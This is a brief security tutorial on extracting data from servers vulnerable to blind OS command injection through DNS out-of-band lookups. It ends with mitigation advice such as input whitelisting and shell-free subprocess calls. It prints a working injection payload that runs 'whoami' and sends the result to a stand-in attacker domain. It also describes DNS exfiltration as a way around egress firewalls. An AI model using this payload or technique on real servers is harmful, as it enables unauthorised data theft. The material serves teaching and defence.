# Data Extraction in Blind Injection (OOB)

If you have confirmed a Blind OS Command Injection using a time delay, the next step is extracting data (like reading `/etc/passwd`). Since the server won't print it to the screen, you have to force the server to send the data to you via a different channel. This is called Out-of-Band (OOB) interaction.

**The Exploit (DNS Exfiltration):**
You use Command Substitution to read a file, attach the contents to a domain name you own, and force the server to look it up.

You own the domain `hacker-server.com`. You use a tool like Burp Collaborator to catch DNS requests.

Payload: `127.0.0.1; ping -c 1 $(whoami).hacker-server.com`

**How it works:**
1. The server executes the `$(whoami)` command first. Let's say the result is `www-data`.
2. The server takes that result and builds the ping command: `ping -c 1 www-data.hacker-server.com`.
3. To ping that address, the server must perform a DNS lookup. It reaches out across the internet to ask: "Where is www-data.hacker-server.com?"
4. Your Burp Collaborator server receives the DNS request. You look at your logs and see the request for `www-data`. 
5. You have successfully extracted the username without the web application ever printing it to the screen!

**Where to Look (Golden Points):**
*   **Bypassing Firewalls:** Servers often have strict firewalls preventing outgoing HTTP requests (`curl` or `wget`), but they almost *never* block outgoing DNS requests (because they need DNS to function). DNS exfiltration is the most reliable way to steal data from a locked-down server.

<br>

# Prevention / Mitigation
*   **Avoid Calling OS Commands:** The best defense is to never use functions like `system()`, `exec()`, or `os.popen()`. Use built-in language libraries instead (e.g., use a native Python library to ping an IP rather than calling the terminal's `ping` command).
*   **Strict Input Validation:** If you must pass user input to a command, validate it against a rigid whitelist of acceptable characters (e.g., strictly alphanumeric).
*   **Use Safe Execution APIs:** If calling a command is unavoidable, use secure APIs that do not invoke a shell. Pass the command and its arguments as an array of strings (e.g., `subprocess.run(['ping', '-c', '4', user_ip])`) so hackers cannot inject shell metacharacters like `;` or `|`.
